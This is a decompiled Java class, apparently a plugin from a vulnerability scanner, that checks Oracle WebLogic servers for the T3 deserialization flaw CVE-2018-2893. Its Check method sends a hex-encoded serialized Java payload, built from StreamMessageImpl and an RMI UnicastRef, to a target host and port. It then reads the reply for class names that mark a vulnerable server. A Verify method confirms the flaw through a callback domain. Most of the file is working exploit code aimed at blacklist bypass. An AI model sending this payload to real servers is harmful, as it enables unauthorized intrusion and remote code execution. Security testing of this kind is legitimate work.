/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2018_2893 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2018-2893)";
    private String descript = "StreamMessageImpl \u7c7b\u53ef\u88ab\u5e8f\u5217\u5316\u5e76\u4e14\u5728\u53cd\u5e8f\u5217\u5316\u65f6\u53ef\u4ee5\u8c03\u7528RMI\u7684\u7c7b\uff0c\u53ef\u4ee5\u7ed5\u8fc7\u9ed1\u540d\u5355\u9650\u5236\u3002";
    private String code = "CVE-2018-2893";

    public String Check(String string) throws Exception {
        String string2 = "aced0005737200257765626c6f6769632e6a6d732e636f6d6d6f6e2e53747265616d4d657373616765496d706c6b88de4d93cbd45d0c00007872001f7765626c6f6769632e6a6d732e636f6d6d6f6e2e4d657373616765496d706c69126161d04df1420c000078707a000001251e200000000000000100000118aced0005737d00000001001a6a6176612e726d692e72656769737472792e5265676973747279787200176a6176612e6c616e672e7265666c6563742e50726f7879e127da20cc1043cb0200014c0001687400254c6a6176612f6c616e672f7265666c6563742f496e766f636174696f6e48616e646c65723b78707372002d6a6176612e726d692e7365727665722e52656d6f74654f626a656374496e766f636174696f6e48616e646c657200000000000000020200007872001c6a6176612e726d692e7365727665722e52656d6f74654f626a656374d361b4910c61331e03000078707732000a556e696361737452656600093132372e302e302e310000f1440000000046911fd80000000000000000000000000000007878";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.3.0", "12.2.1.2", "12.2.1.3"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2018_2893 cVE_2018_2893 = new CVE_2018_2893();
        String string = cVE_2018_2893.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
